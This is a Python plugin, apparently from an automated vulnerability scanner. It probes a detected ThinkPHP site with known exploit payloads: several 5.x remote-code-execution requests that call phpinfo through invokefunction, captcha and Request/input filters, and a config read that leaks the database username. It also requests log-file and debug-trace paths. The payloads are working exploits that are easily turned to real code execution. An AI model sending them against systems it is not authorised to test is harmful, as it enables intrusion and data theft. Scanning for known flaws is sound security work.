"""
thinkphp_check — ThinkPHP 发现时检测已知漏洞
触发条件: cms_finger 识别到 ThinkPHP
动作: 检测常见 ThinkPHP RCE/信息泄露漏洞
"""
import sys
import os
import json
import re
import httpx

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

# ThinkPHP 已知漏洞检测路径
THINKPHP_CHECKS = [
    # 5.x RCE
    ("5.x 远程代码执行 (s=index/think\\app/invokefunction)", {
        "path": "/?s=index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1",
        "response_contains": ["PHP Version", "phpinfo"],
    }),
    ("5.x 远程代码执行 (s=captcha)", {
        "path": "/index.php?s=captcha",
        "method": "POST",
        "body": "_method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1",
        "response_contains": ["PHP Version", "phpinfo"],
    }),
    # 日志泄露
    ("运行时日志泄露", {
        "path": "/runtime/log/202301/01.log",
        "response_not_empty": True,
        "alt_paths": ["/runtime/log/202201/01.log", "/runtime/log/202302/01.log",
                      "/runtime/log/2023/01/01.log", "/runtime/log/202301.log"],
    }),
    # 5.0.x RCE
    ("5.0.x 远程代码执行", {
        "path": "/?s=index/\\think\\config/get&name=database.username",
        "response_not_empty": True,
        "response_exclude": ["页面错误", "模块不存在", "class not found", "error"],
    }),
    # 控制器路径泄露
    ("控制器路径泄露", {
        "path": "/index.php?s=index/\\think\\view\\driver\\Php/display&content=<?php%20phpinfo();",
        "response_contains": ["PHP Version", "eval", "phpinfo"],
    }),
    # 调试模式信息泄露
    ("调试模式 Trace", {
        "path": "/index.php?show_trace=1",
        "response_contains": ["ThinkPHP", "Trace", "RUN"],
    }),
    # 5.1/5.2 RCE
    ("5.1.x-5.2.x 远程代码执行", {
        "path": "/index.php?s=index/\\think\\Request/input&filter=phpinfo&data=1",
        "response_contains": ["PHP Version", "phpinfo"],
    }),
    # 默认管理入口
    ("默认管理入口", {
        "path": "/admin.php",
        "response_not_empty": True,
    }),
    ("默认管理入口2", {
        "path": "/admin",
        "response_not_empty": True,
    }),
]


def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--db", required=True)
    parser.add_argument("--asset", required=True, help="ThinkPHP URL")
    args = parser.parse_args()

    base = args.asset.rstrip("/")
    if not base.startswith("http"):
        for scheme in ("https://", "http://"):
            if scheme + args.target in args.asset:
                break
        base = f"https://{args.asset}"

    client = httpx.Client(timeout=10, verify=False, follow_redirects=False)
    findings = []
    confirmed_vulns = []

    for name, check in THINKPHP_CHECKS:
        path = check["path"]
        method = check.get("method", "GET")
        body = check.get("body", None)
        resp = None

        # 尝试主路径
        url = base + path if not path.startswith("http") else path
        try:
            if method == "POST":
                resp = client.post(url, content=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
            else:
                resp = client.get(url)
        except Exception:
            pass

        if not resp or resp.status_code == 404:
            # 尝试 alt_paths
            for alt in check.get("alt_paths", []):
                try:
                    alt_url = base + alt if not alt.startswith("http") else alt
                    resp = client.get(alt_url)
                    if resp and resp.status_code != 404:
                        break
                except Exception:
                    continue

        matched = False
        if resp:
            text = resp.text
            if "response_contains" in check:
                for phrase in check["response_contains"]:
                    if phrase in text:
                        matched = True
                        confirmed_vulns.append(name)
                        break
            elif "response_not_empty" in check and text and len(text) > 50:
                exclude = check.get("response_exclude", [])
                if not any(e in text for e in exclude):
                    matched = True
                    findings.append(f"{name}: HTTP {resp.status_code} ({len(text)}B)")

            if matched:
                findings.append(f"★ {name}: HTTP {resp.status_code} ({len(text)}B) [已确认]")

    output = {
        "status": "ok" if findings else "partial",
        "action": "thinkphp_check",
        "total_checks": len(THINKPHP_CHECKS),
        "vulnerable": confirmed_vulns,
        "findings": findings[:20],
        "summary": f"检测 {len(THINKPHP_CHECKS)} 项: 发现 {len(confirmed_vulns)} 个漏洞" if confirmed_vulns
                   else f"检测 {len(THINKPHP_CHECKS)} 项: 未发现已知漏洞"
    }
    print(json.dumps(output, ensure_ascii=False))


if __name__ == "__main__":
    main()
